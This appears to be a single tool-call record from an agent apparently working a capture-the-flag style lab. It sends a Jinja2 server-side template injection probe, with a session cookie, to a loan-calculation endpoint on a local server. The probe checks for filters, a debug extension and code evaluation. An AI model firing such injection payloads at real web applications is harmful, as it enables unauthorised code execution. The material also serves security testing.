# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s; if 200 with digits then debug/dict tested; if 500 then debug blocked or error; if 400 with non-numeric output then debug produces text","directly_call_identifier":"test_debug_block_and_dict_func","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI","https":"auto","method":"GET","query-params":"principal={%if (('%s') % dict(FLAG=1)) == '1'%}{%print(1)%}{%endif%}{%if cycler is defined%}{%for k in cycler([1])%}{%print(2)%}{%endfor%}{%endif%}{%print(7*7)%}\u0026payment=212.47\u0026term=60","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32848/total_loan_payments"}}
```

